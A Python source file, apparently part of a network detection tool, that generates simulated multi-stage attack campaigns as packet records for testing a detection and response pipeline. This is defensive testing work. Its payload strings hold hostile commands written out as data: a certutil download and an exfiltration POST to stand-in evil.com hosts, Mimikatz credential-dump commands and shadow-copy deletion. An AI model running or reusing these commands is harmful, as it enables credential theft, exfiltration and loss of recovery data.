"""Realistic Attack Simulator — generates multi-stage attacks for testing.

Unlike simple packet generators, this creates coordinated attack campaigns:
- APT: Phishing → lateral movement → credential dump → exfiltration
- Ransomware: Delivery → encryption → shadow copy delete → ransom note
- Brute Force: VPN probe → credential spray → privilege escalation
- Port Scan: Reconnaissance → service enumeration → exploitation
- DDoS: SYN flood → amplification → service degradation

Each attack generates packets that flow through the full pipeline:
capture → DPI → AI classify → auto-respond → forensic log
"""

from __future__ import annotations

import random
import time
from dataclasses import dataclass, field
from typing import Optional


@dataclass
class AttackStage:
    """A single stage in an attack campaign."""
    name: str
    description: str
    technique_id: str  # MITRE ATT&CK
    packets: list[dict] = field(default_factory=list)
    severity: str = "medium"
    src_ip: str = ""
    dst_ip: str = ""

    def to_dict(self) -> dict:
        return {
            "name": self.name,
            "description": self.description,
            "technique_id": self.technique_id,
            "severity": self.severity,
            "packet_count": len(self.packets),
            "src_ip": self.src_ip,
            "dst_ip": self.dst_ip,
        }


@dataclass
class AttackCampaign:
    """A complete attack campaign with multiple stages."""
    campaign_id: str
    name: str
    description: str
    attack_type: str
    stages: list[AttackStage] = field(default_factory=list)
    start_time: float = 0
    end_time: float = 0
    total_packets: int = 0
    threats_detected: int = 0
    responses_triggered: int = 0
    ips_blocked: list[str] = field(default_factory=list)

    def to_dict(self) -> dict:
        return {
            "campaign_id": self.campaign_id,
            "name": self.name,
            "description": self.description,
            "attack_type": self.attack_type,
            "stages": [s.to_dict() for s in self.stages],
            "duration_seconds": round(self.end_time - self.start_time, 2),
            "total_packets": self.total_packets,
            "threats_detected": self.threats_detected,
            "responses_triggered": self.responses_triggered,
            "ips_blocked": self.ips_blocked,
        }


class AttackSimulator:
    """Generates realistic multi-stage attack campaigns."""

    # Internal network targets
    INTERNAL_IPS = [
        "10.0.1.5", "10.0.1.12", "10.0.2.8", "10.0.2.15",
        "10.0.3.3", "10.0.4.18", "10.0.5.32", "10.0.5.64",
    ]

    SERVER_IPS = [
        "10.0.1.1", "10.0.2.1", "10.0.3.1",  # Gateways
        "10.0.1.100", "10.0.2.200",  # DC, File server
    ]

    # External attacker IPs
    ATTACKER_IPS = [
        "185.220.101.1", "203.0.113.45", "91.215.85.142",
        "45.33.32.156", "198.51.100.23",
    ]

    _counter = 0

    def generate_campaign(self, attack_type: str = "apt") -> AttackCampaign:
        """Generate a complete attack campaign."""
        self._counter += 1
        campaigns = {
            "apt": self._generate_apt,
            "ransomware": self._generate_ransomware,
            "brute_force": self._generate_brute_force,
            "port_scan": self._generate_port_scan,
            "ddos": self._generate_ddos,
        }
        generator = campaigns.get(attack_type, self._generate_apt)
        return generator()

    def _generate_apt(self) -> AttackCampaign:
        """Advanced Persistent Threat — multi-stage with lateral movement."""
        attacker = random.choice(self.ATTACKER_IPS)
        target = random.choice(self.INTERNAL_IPS)
        server = random.choice(self.SERVER_IPS)

        stages = [
            AttackStage(
                name="Initial Access — Phishing Payload",
                description=f"Malicious document delivered to user, downloads payload from {attacker}",
                technique_id="T1566",
                severity="high",
                src_ip=attacker, dst_ip=target,
                packets=self._make_packets(
                    attacker, target, 443, 49152, "HTTPS", 5,
                    payload=b"POST /payload.exe HTTP/1.1\r\nHost: drop.evil.com\r\nContent-Length: 42\r\n\r\ncertutil.exe -urlcache -split -f http://drop.evil.com/payload.exe",
                ),
            ),
            AttackStage(
                name="Execution — PowerShell Empire",
                description="PowerShell cradle executes in-memory payload",
                technique_id="T1059.001",
                severity="high",
                src_ip=target, dst_ip=attacker,
                packets=self._make_packets(
                    target, attacker, 49152, 443, "HTTPS", 8,
                    payload=b"powershell -enc SQBmACgA[...base64...]",
                ),
            ),
            AttackStage(
                name="Credential Access — Mimikatz Dump",
                description="LSASS memory dumped, credentials extracted",
                technique_id="T1003.001",
                severity="critical",
                src_ip=target, dst_ip=target,
                packets=self._make_packets(
                    target, target, 0, 0, "TCP", 3,
                    payload=b"sekurlsa::logonpasswords",
                ),
            ),
            AttackStage(
                name="Lateral Movement — Pass-the-Hash to DC",
                description=f"Stolen hashes used to access domain controller {server}",
                technique_id="T1550.002",
                severity="critical",
                src_ip=target, dst_ip=server,
                packets=self._make_packets(
                    target, server, 445, 445, "SMB", 6,
                    payload=b"NTLMSSP negotiate",
                ),
            ),
            AttackStage(
                name="Data Exfiltration — C2 Channel",
                description=f"Compressed data exfiltrated to {attacker} over HTTPS",
                technique_id="T1048.003",
                severity="critical",
                src_ip=target, dst_ip=attacker,
                packets=self._make_packets(
                    target, attacker, 49152, 443, "HTTPS", 10,
                    payload=b"POST /upload HTTP/1.1\r\nHost: c2.evil.com\r\nContent-Length: 524288\r\n\r\n[compressed AD dump]",
                ),
            ),
        ]

        total = sum(len(s.packets) for s in stages)
        return AttackCampaign(
            campaign_id=f"APT-{self._counter:04d}",
            name="Advanced Persistent Threat",
            description="Full APT kill chain: phishing → execution → credential theft → lateral movement → exfiltration",
            attack_type="apt",
            stages=stages,
            start_time=time.time(),
            end_time=time.time(),
            total_packets=total,
        )

    def _generate_ransomware(self) -> AttackCampaign:
        """Ransomware attack — encryption + destruction."""
        attacker = random.choice(self.ATTACKER_IPS)
        target = random.choice(self.INTERNAL_IPS)

        stages = [
            AttackStage(
                name="Delivery — Malicious Email Attachment",
                description="Weaponized PDF with embedded macros",
                technique_id="T1566.001",
                severity="high",
                src_ip=attacker, dst_ip=target,
                packets=self._make_packets(attacker, target, 443, 49152, "HTTPS", 3,
                    payload=b"GET /invoice.pdf HTTP/1.1\r\nHost: docs.sharepoint-internal.com"),
            ),
            AttackStage(
                name="Encryption — File System Encryption",
                description=f"RSA-2048 encryption of all files on {target}",
                technique_id="T1486",
                severity="critical",
                src_ip=target, dst_ip=target,
                packets=self._make_packets(target, target, 0, 0, "TCP", 15,
                    payload=b"encrypt.exe --target C:\\ --algo AES-256-RSA"),
            ),
            AttackStage(
                name="Impact — Shadow Copy Deletion",
                description="Volume shadow copies deleted to prevent recovery",
                technique_id="T1490",
                severity="critical",
                src_ip=target, dst_ip=target,
                packets=self._make_packets(target, target, 0, 0, "TCP", 2,
                    payload=b"vssadmin delete shadows /all /quiet"),
            ),
            AttackStage(
                name="Impact — Ransom Note Deployment",
                description="README.txt dropped on every encrypted directory",
                technique_id="T1489",
                severity="critical",
                src_ip=target, dst_ip=target,
                packets=self._make_packets(target, target, 0, 0, "TCP", 1,
                    payload=b"YOUR FILES ARE ENCRYPTED. PAY 2 BTC TO RECOVER."),
            ),
        ]

        total = sum(len(s.packets) for s in stages)
        return AttackCampaign(
            campaign_id=f"RANSOM-{self._counter:04d}",
            name="Ransomware Attack",
            description="LockBit-style ransomware: delivery → encryption → shadow delete → ransom note",
            attack_type="ransomware",
            stages=stages,
            start_time=time.time(),
            end_time=time.time(),
            total_packets=total,
        )

    def _generate_brute_force(self) -> AttackCampaign:
        """Brute force — credential spraying + escalation."""
        attacker = random.choice(self.ATTACKER_IPS)
        target = random.choice(self.SERVER_IPS)

        # Generate 50 login attempts
        login_packets = []
        for i in range(50):
            user = random.choice(["admin", "svc_backup", "jsmith", "administrator"])
            login_packets.extend(
                self._make_packets(attacker, target, random.randint(40000, 60000), 3389, "TCP", 1,
                    payload=f"RDP login attempt #{i+1}: {user}".encode())
            )

        stages = [
            AttackStage(
                name="Reconnaissance — VPN Brute Force",
                description=f"50 credential attempts against {target} VPN",
                technique_id="T1110",
                severity="high",
                src_ip=attacker, dst_ip=target,
                packets=login_packets[:20],
            ),
            AttackStage(
                name="Initial Access — Successful Login",
                description="Compromised credentials accepted",
                technique_id="T1078",
                severity="critical",
                src_ip=attacker, dst_ip=target,
                packets=self._make_packets(attacker, target, 49152, 3389, "TCP", 5,
                    payload=b"RDP session established with admin privileges"),
            ),
            AttackStage(
                name="Privilege Escalation — Token Manipulation",
                description="SeDebugPrivilege enabled, SYSTEM token impersonation",
                technique_id="T1134",
                severity="critical",
                src_ip=target, dst_ip=target,
                packets=self._make_packets(target, target, 0, 0, "TCP", 3,
                    payload=b"token::elevate /path:lsass.exe"),
            ),
        ]

        total = sum(len(s.packets) for s in stages)
        return AttackCampaign(
            campaign_id=f"BRUTE-{self._counter:04d}",
            name="Brute Force Attack",
            description="Credential spray → successful login → privilege escalation",
            attack_type="brute_force",
            stages=stages,
            start_time=time.time(),
            end_time=time.time(),
            total_packets=total,
        )

    def _generate_port_scan(self) -> AttackCampaign:
        """Port scan — reconnaissance + exploitation probe."""
        attacker = random.choice(self.ATTACKER_IPS)
        target = random.choice(self.INTERNAL_IPS)

        # Generate packets to many ports
        scan_packets = []
        for port in [21, 22, 23, 25, 53, 80, 110, 135, 139, 443, 445, 993, 995, 1433, 3306, 3389, 5432, 8080, 8443]:
            scan_packets.extend(
                self._make_packets(attacker, target, random.randint(40000, 60000), port, "TCP", 1,
                    payload=b"SYN scan probe")
            )

        stages = [
            AttackStage(
                name="Reconnaissance — SYN Port Scan",
                description=f"Full TCP port scan of {target} (19 ports)",
                technique_id="T1046",
                severity="medium",
                src_ip=attacker, dst_ip=target,
                packets=scan_packets,
            ),
            AttackStage(
                name="Exploitation — SMB Vulnerability Probe",
                description="EternalBlue/MS17-010 exploitation attempt",
                technique_id="T1203",
                severity="high",
                src_ip=attacker, dst_ip=target,
                packets=self._make_packets(attacker, target, 49152, 445, "SMB", 4,
                    payload=b"MS17-010 exploit buffer overflow"),
            ),
        ]

        total = sum(len(s.packets) for s in stages)
        return AttackCampaign(
            campaign_id=f"SCAN-{self._counter:04d}",
            name="Port Scan & Exploit",
            description="TCP port scan → SMB exploitation probe",
            attack_type="port_scan",
            stages=stages,
            start_time=time.time(),
            end_time=time.time(),
            total_packets=total,
        )

    def _generate_ddos(self) -> AttackCampaign:
        """DDoS — SYN flood + amplification."""
        attacker = random.choice(self.ATTACKER_IPS)
        target = random.choice(self.SERVER_IPS)

        stages = [
            AttackStage(
                name="SYN Flood",
                description=f"SYN flood targeting {target}:80 (200 packets)",
                technique_id="T1498",
                severity="high",
                src_ip=attacker, dst_ip=target,
                packets=self._make_packets(attacker, target, random.randint(1024, 65535), 80, "TCP", 200,
                    payload=b"SYN flood"),
            ),
            AttackStage(
                name="DNS Amplification",
                description="DNS amplification attack via open resolvers",
                technique_id="T1498.002",
                severity="high",
                src_ip=attacker, dst_ip=target,
                packets=self._make_packets("8.8.8.8", target, 53, random.randint(1024, 65535), "UDP", 50,
                    payload=b"\x00\x01\x01\x00" + b"\xff" * 500),
            ),
        ]

        total = sum(len(s.packets) for s in stages)
        return AttackCampaign(
            campaign_id=f"DDOS-{self._counter:04d}",
            name="DDoS Attack",
            description="SYN flood + DNS amplification against critical server",
            attack_type="ddos",
            stages=stages,
            start_time=time.time(),
            end_time=time.time(),
            total_packets=total,
        )

    def _make_packets(
        self, src_ip: str, dst_ip: str,
        src_port: int, dst_port: int,
        protocol: str, count: int,
        payload: bytes = b"",
    ) -> list[dict]:
        """Generate a batch of packet dicts for a given flow."""
        packets = []
        for _ in range(count):
            packets.append({
                "src_ip": src_ip,
                "dst_ip": dst_ip,
                "src_port": src_port or random.randint(40000, 65535),
                "dst_port": dst_port or random.randint(1, 65535),
                "protocol": protocol,
                "length": random.randint(60, max(len(payload) + 40, 1500)),
                "payload": payload,
            })
        return packets

    def list_scenarios(self) -> list[dict]:
        """List available attack scenarios."""
        return [
            {"id": "apt", "name": "Advanced Persistent Threat", "description": "Multi-stage attack with lateral movement, credential theft, and data exfiltration", "stages": 5, "mitre_techniques": ["T1566", "T1059.001", "T1003.001", "T1550.002", "T1048.003"]},
            {"id": "ransomware", "name": "Ransomware Attack", "description": "Encryption-based attack with shadow copy destruction", "stages": 4, "mitre_techniques": ["T1566.001", "T1486", "T1490", "T1489"]},
            {"id": "brute_force", "name": "Brute Force Attack", "description": "Credential spraying with privilege escalation", "stages": 3, "mitre_techniques": ["T1110", "T1078", "T1134"]},
            {"id": "port_scan", "name": "Port Scan & Exploit", "description": "TCP port scan followed by SMB exploitation", "stages": 2, "mitre_techniques": ["T1046", "T1203"]},
            {"id": "ddos", "name": "DDoS Attack", "description": "SYN flood + DNS amplification", "stages": 2, "mitre_techniques": ["T1498", "T1498.002"]},
        ]


# Singleton
attack_simulator = AttackSimulator()
